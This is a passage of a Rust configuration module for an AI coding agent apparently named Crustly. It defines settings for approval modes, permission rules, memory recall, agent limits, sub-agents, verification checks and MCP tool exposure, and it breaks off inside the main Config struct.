//! Configuration Module
//!
//! Handles application configuration loading, validation, and management.

pub mod crabrace;
pub mod credentials;
pub mod git;
pub mod openai_compatible;
pub mod project;
pub mod secrets;
pub mod ui;
mod unknown;

pub use crabrace::CrabraceConfig;
pub use credentials::{KeyProvenance, KeySource};
pub use git::{CommitMode, ForcedPush, GitConfig};
pub use openai_compatible::{OpenAICompatibleConfig, OpenAICompatibleTimeouts};
pub use project::{MapFocus, ProjectInitConfig, RepoMapConfig};
pub use secrets::{ProviderSecrets, SecretString};
pub use ui::{UiConfig, UiTheme};

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::{Path, PathBuf};

/// How much a run asks (`[plan_mode] mode`, `Shift+Tab` in the TUI).
///
/// `[security]` applies in every mode. Architect / Editor has its own rules
/// (`llm::agent::authorization`).
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum PlanExecMode {
    /// Ask before each file change and command, except commands listed in
    /// `allow_bash`.
    #[default]
    Interactive,
    /// Once a plan is approved, changes to the files it lists run without
    /// asking. Everything else asks as in `Interactive`.
    AutoPlan,
    /// No approval prompts.
    FullAuto,
}

/// Plan mode configuration (`[plan_mode]` section).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct PlanModeConfig {
    #[serde(default)]
    pub mode: PlanExecMode,
    /// Risk score (0–100) above which auto-run pauses for approval.
    #[serde(default = "default_risk_threshold")]
    pub auto_approval_threshold: u8,
    /// Maximum iterations for full-auto mode before forcing a stop.
    #[serde(default = "default_max_iterations")]
    pub max_auto_iterations: u32,
}

fn default_risk_threshold() -> u8 {
    70
}
fn default_max_iterations() -> u32 {
    20
}

/// Security configuration (`[security]` section).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct SecurityConfig {
    /// Programs that `bash` and `powershell` run without asking.
    #[serde(default)]
    pub allow_bash: Vec<String>,
    /// Absolute paths that are always denied.
    #[serde(default)]
    pub deny_paths: Vec<String>,
    /// Tool names that are always denied.
    #[serde(default)]
    pub deny_tools: Vec<String>,
}

impl SecurityConfig {
    /// Build a composable permission policy from this security config.
    pub fn to_policy(&self) -> Box<dyn crate::llm::tools::sandbox::PermissionPolicy> {
        use crate::llm::tools::sandbox::{
            AllowAll, AndPolicy, BashCommandAllowlist, DenyPathPrefixRule, DenyToolRule,
        };

        let mut rules: Vec<Box<dyn crate::llm::tools::sandbox::PermissionPolicy>> = Vec::new();

        if !self.allow_bash.is_empty() {
            rules.push(Box::new(BashCommandAllowlist {
                allowed_programs: self.allow_bash.clone(),
            }));
        }

        for tool in &self.deny_tools {
            rules.push(Box::new(DenyToolRule::new(tool)));
        }

        for path in &self.deny_paths {
            rules.push(Box::new(DenyPathPrefixRule::new(path)));
        }

        if rules.is_empty() {
            Box::new(AllowAll)
        } else {
            Box::new(AndPolicy(rules))
        }
    }
}

/// Memory / context configuration (`[memory]` section).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MemoryConfig {
    /// No effect. Episodic memory injection was removed; the key is still
    /// accepted so existing config files keep loading.
    #[serde(default = "default_episodic_budget")]
    pub episodic_budget_tokens: i32,
    /// No effect. The codebase symbol index it switched was removed; the
    /// key is still accepted so existing config files keep loading.
    #[serde(default = "default_true")]
    pub enable_codebase_index: bool,
    /// No effect. Accepted so existing config files keep loading.
    #[serde(default = "default_compaction_threshold")]
    pub compaction_threshold: f64,
    /// Add the project's notes files (AGENTS.md, CLAUDE.md, CRUSTLY.md,
    /// `.crustly/memory.md`) to the system prompt, within a token budget.
    #[serde(default = "default_true")]
    pub project_notes: bool,
    /// Log requests that edited files or ran several tool rounds to
    /// `.crustly/progress.md` in the working directory.
    #[serde(default = "default_true")]
    pub progress_file: bool,
    /// Long-term memory (docs/improve-memory.md): stored in the database and
    /// recalled into requests. `false` keeps `save_memory` on its v1 file.
    #[serde(default = "default_true")]
    pub long_term: bool,
    /// Token budget for recalled memories, at most a sixteenth of the model's
    /// context window (the window limit applies on top of this).
    #[serde(default = "default_recall_max_tokens")]
    pub recall_max_tokens: u32,
    /// Memories at or above this importance (1-5) of kind preference,
    /// convention or decision are always recalled first, within half the budget.
    #[serde(default = "default_pinned_min_importance")]
    pub pinned_min_importance: u8,
    /// Add a "Recent work" section from the progress log on a session's first request.
    #[serde(default = "default_true")]
    pub recent_work: bool,
    /// Semantic recall (`[memory.embeddings]`, docs/improve-memory.md §16).
    #[serde(default)]
    pub embeddings: MemoryEmbeddingsConfig,
    /// Automatic extraction of memories from conversations (`[memory.extraction]`).
    #[serde(default)]
    pub extraction: MemoryExtractionConfig,
    /// Retention and consolidation (`[memory.lifecycle]`, section 13.4).
    #[serde(default)]
    pub lifecycle: MemoryLifecycleConfig,
    /// Code knowledge from an okf-rs bundle, through okf-mcp
    /// (`[memory.code_knowledge]`, section 23).
    #[serde(default)]
    pub code_knowledge: MemoryCodeKnowledgeConfig,
}

/// `[memory.code_knowledge]` (docs/improve-memory.md §23): memories
/// anchored to the functions and types of an okf-rs bundle.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct MemoryCodeKnowledgeConfig {
    /// "auto" (on when the command is found and the project has a bundle),
    /// "on" (the same, and a missing command or bundle is reported), or
    /// "off" (no trace of the feature).
    #[serde(default = "default_code_knowledge_enabled")]
    pub enabled: String,
    /// The okf-mcp executable, a name on PATH or a path.
    #[serde(default = "default_code_knowledge_command")]
    pub command: String,
    /// Longest wait for one okf-mcp query; past it, recall carries on
    /// without code knowledge for that request.
    #[serde(default = "default_code_knowledge_timeout_ms")]
    pub query_timeout_ms: u64,
    /// Also offer okf-mcp's tools to the model, with the full tool profile
    /// only (their schemas cost about 1,300 tokens per request).
    #[serde(default)]
    pub expose_tools: bool,
}

impl Default for MemoryCodeKnowledgeConfig {
    fn default() -> Self {
        Self {
            enabled: default_code_knowledge_enabled(),
            command: default_code_knowledge_command(),
            query_timeout_ms: default_code_knowledge_timeout_ms(),
            expose_tools: false,
        }
    }
}

fn default_code_knowledge_enabled() -> String {
    "auto".to_string()
}
fn default_code_knowledge_command() -> String {
    "okf-mcp".to_string()
}
fn default_code_knowledge_timeout_ms() -> u64 {
    300
}

/// `[memory.embeddings]`: where vectors come from, and how they are used.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MemoryEmbeddingsConfig {
    /// "none" (keyword recall only), "ollama" or "openai-compatible".
    #[serde(default = "default_embed_provider")]
    pub provider: String,
    #[serde(default = "default_embed_model")]
    pub model: String,
    #[serde(default = "default_embed_base_url")]
    pub base_url: String,
    /// Longest wait for a query embedding before falling back to keywords.
    #[serde(default = "default_embed_query_timeout_ms")]
    pub query_timeout_ms: u64,
    /// Memories embedded per request to the server.
    #[serde(default = "default_embed_batch_size")]
    pub batch_size: usize,
    /// Cosine similarity below which a memory is not relevant. Depends on the
    /// model; recalibrate when it changes.
    #[serde(default = "default_embed_min_similarity")]
    pub min_similarity: f32,
    /// Task prefix for queries; the built-in one for the model when unset.
    #[serde(default)]
    pub query_prefix: Option<String>,
    /// Task prefix for stored memories; the built-in one for the model when unset.
    #[serde(default)]
    pub document_prefix: Option<String>,
    /// Name of the environment variable holding the API key, for
    /// openai-compatible servers that need one.
    #[serde(default)]
    pub api_key_env: Option<String>,
}

impl Default for MemoryEmbeddingsConfig {
    fn default() -> Self {
        Self {
            provider: default_embed_provider(),
            model: default_embed_model(),
            base_url: default_embed_base_url(),
            query_timeout_ms: default_embed_query_timeout_ms(),
            batch_size: default_embed_batch_size(),
            min_similarity: default_embed_min_similarity(),
            query_prefix: None,
            document_prefix: None,
            api_key_env: None,
        }
    }
}

fn default_embed_provider() -> String {
    "none".to_string()
}
fn default_embed_model() -> String {
    "nomic-embed-text".to_string()
}
fn default_embed_base_url() -> String {
    "http://localhost:11434".to_string()
}
fn default_embed_query_timeout_ms() -> u64 {
    1500
}
fn default_embed_batch_size() -> usize {
    16
}
fn default_embed_min_similarity() -> f32 {
    0.35
}

/// `[memory.extraction]`: learning memories from conversations
/// (docs/improve-memory.md §12, §16). Off unless `enabled` is set.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MemoryExtractionConfig {
    /// Extract memories after conversations. Off by default.
    #[serde(default)]
    pub enabled: bool,
    /// Only "inherit" (the active provider) is supported for now.
    #[serde(default = "default_extraction_provider")]
    pub provider: String,
    /// Model for extraction; empty uses the provider's current model.
    #[serde(default)]
    pub model: String,
    /// Extract after this many new user messages.
    #[serde(default = "default_extraction_every")]
    pub every_n_user_messages: usize,
    /// Most memories kept from one run (an episode is extra).
    #[serde(default = "default_extraction_max")]
    pub max_per_run: usize,
    /// Least importance (1-5) a candidate needs to be kept.
    #[serde(default = "default_extraction_min_importance")]
    pub min_importance: u8,
    /// Extracted memories wait as pending until approved.
    #[serde(default)]
    pub review: bool,
}

impl Default for MemoryExtractionConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            provider: default_extraction_provider(),
            model: String::new(),
            every_n_user_messages: default_extraction_every(),
            max_per_run: default_extraction_max(),
            min_importance: default_extraction_min_importance(),
            review: false,
        }
    }
}

fn default_extraction_provider() -> String {
    "inherit".to_string()
}
fn default_extraction_every() -> usize {
    6
}
fn default_extraction_max() -> usize {
    5
}
fn default_extraction_min_importance() -> u8 {
    3
}

impl Default for MemoryConfig {
    fn default() -> Self {
        Self {
            episodic_budget_tokens: default_episodic_budget(),
            enable_codebase_index: true,
            compaction_threshold: default_compaction_threshold(),
            project_notes: true,
            progress_file: true,
            long_term: true,
            recall_max_tokens: default_recall_max_tokens(),
            pinned_min_importance: default_pinned_min_importance(),
            recent_work: true,
            embeddings: MemoryEmbeddingsConfig::default(),
            extraction: MemoryExtractionConfig::default(),
            lifecycle: MemoryLifecycleConfig::default(),
            code_knowledge: MemoryCodeKnowledgeConfig::default(),
        }
    }
}

impl MemoryConfig {
    /// Replace out-of-range values with their defaults, logging each one.
    /// Memory settings must never stop Crustly from starting.
    pub fn sanitized(mut self) -> Self {
        if !(1..=5).contains(&self.pinned_min_importance) {
            tracing::warn!(
                "memory.pinned_min_importance {} is outside 1-5; using {}",
                self.pinned_min_importance,
                default_pinned_min_importance()
            );
            self.pinned_min_importance = default_pinned_min_importance();
        }
        if !(1..=4000).contains(&self.recall_max_tokens) {
            tracing::warn!(
                "memory.recall_max_tokens {} is outside 1-4000; using {}",
                self.recall_max_tokens,
                default_recall_max_tokens()
            );
            self.recall_max_tokens = default_recall_max_tokens();
        }
        let code = &mut self.code_knowledge;
        if !matches!(code.enabled.as_str(), "auto" | "on" | "off") {
            tracing::warn!(
                "memory.code_knowledge.enabled {:?} is not auto, on or off; using auto",
                code.enabled
            );
            code.enabled = default_code_knowledge_enabled();
        }
        if !(10..=10_000).contains(&code.query_timeout_ms) {
            tracing::warn!(
                "memory.code_knowledge.query_timeout_ms {} is outside 10-10000; using 300",
                code.query_timeout_ms
            );
            code.query_timeout_ms = default_code_knowledge_timeout_ms();
        }
        if code.command.trim().is_empty() {
            code.command = default_code_knowledge_command();
        }
        let life = &mut self.lifecycle;
        if !(1..=3650).contains(&life.episode_retention_days) {
            tracing::warn!(
                "memory.lifecycle.episode_retention_days {} is outside 1-3650; using 180",
                life.episode_retention_days
            );
            life.episode_retention_days = 180;
        }
        let x = &mut self.extraction;
        if !(1..=100).contains(&x.every_n_user_messages) {
            tracing::warn!(
                "memory.extraction.every_n_user_messages {} is outside 1-100; using 6",
                x.every_n_user_messages
            );
            x.every_n_user_messages = default_extraction_every();
        }
        if !(1..=5).contains(&x.max_per_run) {
            tracing::warn!(
                "memory.extraction.max_per_run {} is outside 1-5; using 5",
                x.max_per_run
            );
            x.max_per_run = default_extraction_max();
        }
        if !(1..=5).contains(&x.min_importance) {
            tracing::warn!(
                "memory.extraction.min_importance {} is outside 1-5; using 3",
                x.min_importance
            );
            x.min_importance = default_extraction_min_importance();
        }
        if x.provider != "inherit" {
            tracing::warn!(
                "memory.extraction.provider {:?} is not supported yet; using inherit",
                x.provider
            );
            x.provider = "inherit".to_string();
        }
        let e = &mut self.embeddings;
        if !matches!(e.provider.as_str(), "none" | "ollama" | "openai-compatible") {
            tracing::warn!(
                "memory.embeddings.provider {:?} is unknown; semantic recall is off",
                e.provider
            );
            e.provider = default_embed_provider();
        }
        if !(0.0..1.0).contains(&e.min_similarity) {
            tracing::warn!(
                "memory.embeddings.min_similarity {} is outside 0-1; using {}",
                e.min_similarity,
                default_embed_min_similarity()
            );
            e.min_similarity = default_embed_min_similarity();
        }
        if !(1..=256).contains(&e.batch_size) {
            tracing::warn!(
                "memory.embeddings.batch_size {} is outside 1-256; using 16",
                e.batch_size
            );
            e.batch_size = default_embed_batch_size();
        }
        if !(1..=60_000).contains(&e.query_timeout_ms) {
            tracing::warn!(
                "memory.embeddings.query_timeout_ms {} is outside 1-60000; using 1500",
                e.query_timeout_ms
            );
            e.query_timeout_ms = default_embed_query_timeout_ms();
        }
        self
    }
}

fn default_recall_max_tokens() -> u32 {
    800
}

fn default_pinned_min_importance() -> u8 {
    4
}

/// Agent loop limits (`[agent]` section). When a limit is reached the agent
/// stops calling tools and answers from the work done so far.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentConfig {
    /// Rounds of tool calls per request.
    #[serde(default = "default_max_tool_rounds")]
    pub max_tool_rounds: usize,
    /// Wall-clock seconds per request; 0 = no limit.
    #[serde(default)]
    pub max_wall_time_secs: u64,
    /// Input + output tokens per request; 0 = no limit.
    #[serde(default)]
    pub max_request_tokens: u32,
    /// Consecutive rounds of tool calls without text before the agent must
    /// answer; 0 = no limit but `max_tool_rounds`. Unset: 6 in the chat, no
    /// limit in `crustly run`, where nobody reads the text.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_silent_rounds: Option<usize>,
    /// Most tokens of one reply, reasoning included, within what is left of
    /// the context window; 0 = all of it.
    #[serde(default = "default_max_reply_tokens")]
    pub max_reply_tokens: u32,
    /// `max_reply_tokens` of single models, by name.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub model_reply_tokens: std::collections::BTreeMap<String, u32>,
    /// The mode of a session whose mode was not chosen: `code` or `ask`.
    #[serde(default)]
    pub default_mode: crate::llm::agent::ChatMode,
    /// Requests in Ask mode (`[agent.ask]`).
    #[serde(default)]
    pub ask: AskConfig,
}

/// Ask mode (`[agent.ask]` section).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AskConfig {
    /// Rounds of tool calls per Ask request. `[agent] max_tool_rounds`
    /// applies too: the lower of the two counts.
    #[serde(default = "default_ask_tool_rounds")]
    pub max_tool_rounds: usize,
}

impl Default for AskConfig {
    fn default() -> Self {
        Self {
            max_tool_rounds: default_ask_tool_rounds(),
        }
    }
}

fn default_ask_tool_rounds() -> usize {
    12
}

impl Default for AgentConfig {
    fn default() -> Self {
        Self {
            max_tool_rounds: default_max_tool_rounds(),
            max_wall_time_secs: 0,
            max_request_tokens: 0,
            max_silent_rounds: None,
            max_reply_tokens: default_max_reply_tokens(),
            model_reply_tokens: Default::default(),
            default_mode: Default::default(),
            ask: AskConfig::default(),
        }
    }
}

fn default_max_tool_rounds() -> usize {
    20
}

fn default_max_reply_tokens() -> u32 {
    crate::llm::agent::budget::MAX_COMPLETION_TOKENS
}

impl AgentConfig {
    /// The limit on silent rounds, `None` when there is none. `unset` applies
    /// when the user did not choose.
    pub fn max_silent_rounds(&self, unset: Option<usize>) -> Option<usize> {
        match self.max_silent_rounds {
            Some(max) => (max > 0).then_some(max),
            None => unset,
        }
    }

    /// How long a reply of each model may be.
    pub fn reply_limits(&self) -> crate::llm::agent::budget::ReplyLimits {
        crate::llm::agent::budget::ReplyLimits::new(
            self.max_reply_tokens,
            self.model_reply_tokens.clone(),
        )
    }

    /// The wall-clock limit, `None` when unlimited.
    pub fn max_wall_time(&self) -> Option<std::time::Duration> {
        (self.max_wall_time_secs > 0)
            .then(|| std::time::Duration::from_secs(self.max_wall_time_secs))
    }

    /// The token limit, `None` when unlimited.
    pub fn max_request_tokens(&self) -> Option<u32> {
        (self.max_request_tokens > 0).then_some(self.max_request_tokens)
    }
}

/// Sub-agents (`[subagents]` section): how many run at once, and the
/// profiles they can be started with.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SubAgentsConfig {
    /// Sub-agents running at the same time. One local GPU serializes
    /// inference anyway, so the default is 1: sub-agents isolate context,
    /// they do not add speed.
    #[serde(default = "default_max_concurrent_subagents")]
    pub max_concurrent: usize,
    /// Profiles by name (`[subagents.profiles.<name>]`). A profile named
    /// like a built-in one (`explorer`, `implementer`, `reviewer`,
    /// `general`) overrides only the fields it sets.
    #[serde(default)]
    pub profiles: std::collections::HashMap<String, AgentProfileConfig>,
}

impl Default for SubAgentsConfig {
    fn default() -> Self {
        Self {
            max_concurrent: default_max_concurrent_subagents(),
            profiles: std::collections::HashMap::new(),
        }
    }
}

fn default_max_concurrent_subagents() -> usize {
    1
}

/// One sub-agent profile (`[subagents.profiles.<name>]`). Unset fields keep
/// the built-in profile's value, or the parent agent's setting.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct AgentProfileConfig {
    /// Model to run the sub-agent on (for example a small fast model for
    /// exploration), from `provider` or the active provider.
    #[serde(default)]
    pub model: Option<String>,
    /// The configured provider to run it on; the active one when unset. Not
    /// read from a repository's own configuration.
    #[serde(default)]
    pub provider: Option<String>,
    /// The only tools the sub-agent may use.
    #[serde(default)]
    pub tools: Option<Vec<String>>,
    /// Whether the sub-agent is limited to read-only actions.
    #[serde(default)]
    pub read_only: Option<bool>,
    /// Rounds of tool calls before it must answer.
    #[serde(default)]
    pub max_rounds: Option<usize>,
    /// Consecutive rounds of tool calls without text before it must answer
    /// (default 6; 0 = no limit but `max_rounds`).
    #[serde(default)]
    pub max_silent_rounds: Option<usize>,
    /// Role instructions added to its system prompt.
    #[serde(default)]
    pub instructions: Option<String>,
}

/// The `/architect` workflow (`[architect]` section). The models of its two
/// roles are set in `[subagents.profiles.architect]` and
/// `[subagents.profiles.editor]`.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(default)]
pub struct ArchitectConfig {
    /// Times the editor may correct its work after the check failed;
    /// 0 disables it.
    pub max_fix_rounds: usize,
}

impl Default for ArchitectConfig {
    fn default() -> Self {
        Self { max_fix_rounds: 1 }
    }
}

/// Model routing by request complexity (`[router]` section): each request is
/// classified fast / balanced / powerful from its wording and sent to that
/// tier's model on the active provider. Off by default: on a local server,
/// switching models means loading another one.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct RouterConfig {
    #[serde(default)]
    pub enabled: bool,
    /// Model for simple lookups; defaults to the provider's default model.
    #[serde(default)]
    pub fast: Option<String>,
    /// Model for ordinary edits and explanations.
    #[serde(default)]
    pub balanced: Option<String>,
    /// Model for refactors and deep debugging.
    #[serde(default)]
    pub powerful: Option<String>,
}

/// Fallback provider (`[fallback]` section): when the main provider fails or
/// its context window overflows, the round is sent to this one instead. Off
/// unless a provider is named, since it sends the conversation elsewhere.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FallbackConfig {
    /// A configured provider: `anthropic`, `openai`, `gemini`, `azure`,
    /// `qwen`, `ollama` or `llama_cpp`.
    #[serde(default)]
    pub provider: Option<String>,
    /// Fall back when the main provider is unreachable, rate-limited, times
    /// out or returns a server error.
    #[serde(default = "default_true")]
    pub on_error: bool,
    /// Fall back when the prompt overflows the main model's context window
    /// and compaction cannot free enough of it.
    #[serde(default = "default_true")]
    pub on_overflow: bool,
}

impl Default for FallbackConfig {
    fn default() -> Self {
        Self {
            provider: None,
            on_error: true,
            on_overflow: true,
        }
    }
}

/// The user's policy for the verification engine (`[verification]` section,
/// docs/verification-engine.md §5.2): after the agent changes files, Crustly
/// runs the project's checks. Which checks there are is the project's
/// `.crustly/verification.toml`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct VerificationConfig {
    pub enabled: bool,
    /// One required check, in place of the project's.
    pub command: Option<String>,
    /// Send failures back to the model, and check again.
    pub auto_correct: bool,
    /// 0 to 10.
    pub max_corrections: u32,
    /// For all checks of one request, corrections included.
    pub max_total_secs: u64,
    /// Also limited to 1/8 of the context window.
    pub max_feedback_tokens: usize,
    pub plan_tasks: PlanTaskChecks,
    pub baseline: BaselineMode,
    /// The `command` of a repository's own configuration: it needs the
    /// user's trust. Set while loading, never from a file.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub project_command: Option<String>,
}

impl Config {
    /// The environment variables that hold keys, also those of named
    /// servers: a project's checks do not get them (VER-27).
    pub fn key_variables(&self) -> Vec<String> {
        let builtin = credentials::builtin_specs();
        let named = self.providers.openai_compatible.iter().map(|(name, c)| {
            let default = || crate::llm::provider::openai_compatible::default_api_key_env(name);
            c.api_key_env.clone().unwrap_or_else(default)
        });
        let mut all: Vec<String> = builtin.into_iter().flat_map(|s| s.env_vars).collect();
        all.extend(named);
        all.extend(self.memory.embeddings.api_key_env.clone());
        all
    }
}

/// What runs after each task of a plan.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum PlanTaskChecks {
    Off,
    /// Format, lint and type checks.
    #[default]
    Fast,
    Full,
}

/// How failures that were there before a request are told from new ones.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum BaselineMode {
    /// From results this session already has.
    #[default]
    Cached,
    /// Run the checks before the first edit.
    Eager,
}

impl Default for VerificationConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            command: None,
            auto_correct: false,
            max_corrections: 3,
            max_total_secs: 1_800,
            max_feedback_tokens: 2_000,
            plan_tasks: PlanTaskChecks::default(),
            baseline: BaselineMode::default(),
            project_command: None,
        }
    }
}

impl VerificationConfig {
    /// The values a limit can have. `None` for what is not a limit.
    fn range(key: &str) -> Option<std::ops::RangeInclusive<i64>> {
        match key {
            "max_corrections" => Some(0..=10),
            "max_total_secs" => Some(1..=86_400),
            "max_feedback_tokens" => Some(200..=50_000),
            _ => None,
        }
    }

    /// Replace out-of-range values with their defaults, logging each one.
    pub fn sanitized(mut self) -> Self {
        let default = Self::default();
        let bad = |key: &str, value: u64| {
            let range = Self::range(key).expect("a limit");
            let bad = !i64::try_from(value).is_ok_and(|v| range.contains(&v));
            if bad {
                tracing::warn!(
                    "verification.{key} {value} is outside {range:?}; using the default"
                );
            }
            bad
        };
        if bad("max_corrections", self.max_corrections.into()) {
            self.max_corrections = default.max_corrections;
        }
        if bad("max_total_secs", self.max_total_secs) {
            self.max_total_secs = default.max_total_secs;
        }
        if bad("max_feedback_tokens", self.max_feedback_tokens as u64) {
            self.max_feedback_tokens = default.max_feedback_tokens;
        }
        let blank = |c: &String| c.trim().is_empty();
        self.command = self.command.filter(|c| !blank(c));
        self.project_command = self.project_command.filter(|c| !blank(c));
        self
    }
}

fn default_episodic_budget() -> i32 {
    2_000
}
fn default_compaction_threshold() -> f64 {
    0.80
}
fn default_true() -> bool {
    true
}

/// MCP server configuration (`[[mcp.servers]]`).
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct McpServerConfig {
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    /// When this server's tools are offered to the model. Every tool schema
    /// is sent with every request, so a server with several tools can cost
    /// a small window more than it is worth.
    #[serde(default)]
    pub expose: McpExpose,
    /// Tools of this server, by the server's own names, that you state change
    /// nothing. Only these can run in Ask mode and other read-only requests,
    /// and each call asks first.
    #[serde(default)]
    pub read_only_tools: Vec<String>,
}

/// When an MCP server's tools are offered to the model (`expose`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum McpExpose {
    /// With every tool profile, core included (the default).
    #[default]
    Always,
    /// Only with the full tool profile (windows of 32k tokens or more
    /// under `profile = "auto"`).
    FullProfile,
    /// Never: the server is connected but its tools are not offered.
    Never,
}

/// Tool result cache configuration (`[tool_cache]` section).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ToolCacheConfig {
    /// TTL in seconds for `read_file` results. 0 = no cache.
    #[serde(default = "default_read_file_ttl")]
    pub read_file_secs: u64,
    /// TTL in seconds for `glob` results.
    #[serde(default = "default_glob_ttl")]
    pub glob_secs: u64,
    /// TTL in seconds for `grep` results.
    #[serde(default = "default_grep_ttl")]
    pub grep_secs: u64,
    /// TTL in seconds for `web_search` results.
    #[serde(default = "default_web_search_ttl")]
    pub web_search_secs: u64,
}

fn default_read_file_ttl() -> u64 {
    60
}
fn default_glob_ttl() -> u64 {
    30
}
fn default_grep_ttl() -> u64 {
    30
}
fn default_web_search_ttl() -> u64 {
    300
}

impl Default for ToolCacheConfig {
    fn default() -> Self {
        Self {
            read_file_secs: default_read_file_ttl(),
            glob_secs: default_glob_ttl(),
            grep_secs: default_grep_ttl(),
            web_search_secs: default_web_search_ttl(),
        }
    }
}

impl ToolCacheConfig {}

/// Which tool schemas are sent to the model (`[tools] profile`).
///
/// Every tool schema rides along with every request, so on a small local
/// context window the full set (about 4,800 tokens for the 23 built-in tools)
/// leaves little room for the conversation itself.
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum ToolProfile {
    /// `Core` when the model's context window is small, `Full` otherwise
    /// (see `llm::agent::tool_profile` for the threshold).
    #[default]
    Auto,
    /// Only the core file and shell tools, plus `extra` and MCP tools.
    Core,
    /// Every registered tool.
    Full,
}

/// Tool exposure configuration (`[tools]` section).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ToolsConfig {
    /// Which tools the model sees. Defaults to `auto`.
    #[serde(default)]
    pub profile: ToolProfile,
    /// Tools exposed on top of the core set, e.g. `["plan", "web_fetch"]`.
    /// Ignored by the `full` profile, which already exposes everything.
    #[serde(default)]
    pub extra: Vec<String>,
    /// The shell the model runs commands in.
    #[serde(default)]
    pub shell: ShellChoice,
}

/// `[tools] shell`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum ShellChoice {
    /// PowerShell on Windows, `bash` elsewhere.
    #[default]
    Auto,
    /// The `bash` tool. On Windows it needs Git Bash.
    Bash,
    /// The `powershell` tool, in place of `bash`.
    PowerShell,
}

impl ShellChoice {
    /// Whether `powershell` takes the place of `bash`.
    pub fn is_powershell(self) -> bool {
        match self {
            Self::Auto => cfg!(windows),
            Self::Bash => false,
            Self::PowerShell => true,
        }
    }
}

/// MCP configuration (`[mcp]` section).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct McpConfig {
    #[serde(default)]
    pub servers: Vec<McpServerConfig>,
}

/// Where values that are not in the user's configuration file come from.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Origin {
    /// `--config`: the only file read.
    pub only: Option<PathBuf>,
    /// The files read, lowest priority first.
    pub files: Vec<PathBuf>,
    /// The project's file that sets a key, by its dotted name.
    pub project: std::collections::BTreeMap<String, PathBuf>,
}

impl Origin {
    /// The file that decides `[section] key` in place of the user's own.
    pub fn of(&self, section: &str, key: &str) -> Option<&Path> {
        let project = self.project.get(&format!("{section}.{key}"));
        self.only.as_ref().or(project).map(PathBuf::as_path)
    }
}

/// Where the user's configuration file can be, first choice first.
/// `config.toml` is the documented name; `crustly.toml` is the one the guides
/// gave for a long time (issue #154). `dot_config` is `~/.config` where the
/// platform's own directory is another one (macOS).
fn user_config_candidates(
    config_dir: Option<PathBuf>,
    dot_config: Option<PathBuf>,
) -> Vec<PathBuf> {
    let mut paths = Vec::new();
    for dir in config_dir.into_iter().chain(dot_config) {
        for name in ["config.toml", "crustly.toml"] {
            let path = dir.join("crustly").join(name);
            if !paths.contains(&path) {
                paths.push(path);
            }
        }
    }
    paths
}

/// Whether two paths lead to the same existing file.
fn same_file(a: &Path, b: &Path) -> bool {
    match (fs::canonicalize(a), fs::canonicalize(b)) {
        (Ok(a), Ok(b)) => a == b,
        _ => false,
    }
}

/// Main configuration structure
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Config {
    /// Crabrace integration configuration
    #[serde(default)]
    pub crabrace: CrabraceConfig,

    /// Database configuration
    #[serde(default)]
    pub database: DatabaseConfig,

    /// Logging configuration
    #[serde(default)]
    pub logging: LoggingConfig,

    /// Debug options
    #[serde(default)]
    pub debug: DebugConfig,

    /// LLM provider configurations
    #[serde(default)]
    pub providers: ProviderConfigs,

    /// Plan execution mode
    #[serde(default)]
    pub plan_mode: PlanModeConfig,

    /// Security and permission policy
    #[serde(default)]
    pub security: SecurityConfig,

    /// Memory and context management
    #[serde(default)]
    pub memory: MemoryConfig,

    /// MCP server connections
    #[serde(default)]
    pub mcp: McpConfig,

    /// Tool result cache settings
    #[serde(default)]
    pub tool_cache: ToolCacheConfig,

    /// Which tools are exposed to the model
    #[serde(default)]
    pub tools: ToolsConfig,

    /// Agent loop limits
    #[serde(default)]
    pub agent: AgentConfig,

    /// Edit verification
    #[serde(default)]
    pub verification: VerificationConfig,

    /// Sub-agents and their profiles
    #[serde(default)]
    pub subagents: SubAgentsConfig,

    /// The `/architect` workflow
    #[serde(default)]
    pub architect: ArchitectConfig,

    /// Project profile (`/init`)
    #[serde(default)]
    pub project_init: ProjectInitConfig,

    /// Ranked outline of the code
    #[serde(default)]
    pub repo_map: RepoMapConfig,

    /// Checkpoints, undo and commits
    #[serde(default)]
    pub git: GitConfig,

    /// What the files say that was not applied: settings a repository may not
    /// change, and settings Crustly does not know.
    #[serde(skip)]
    pub ignored_keys: Vec<String>,

    /// The interface
